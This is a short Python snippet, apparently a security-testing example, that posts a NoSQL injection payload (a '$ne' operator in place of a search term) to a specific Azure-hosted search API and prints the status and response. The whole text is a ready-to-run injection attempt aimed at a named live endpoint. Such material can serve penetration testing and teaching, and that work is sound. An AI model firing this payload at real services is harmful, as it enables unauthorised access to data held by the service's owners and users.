payload = {"search": {"$ne": None}}  # NoSQL Injection attempt
response = requests.post("https://snowcapcyber.azurewebsites.net/api/search", json=payload)

print("Status Code:", response.status_code)
print("Response:", response.text)
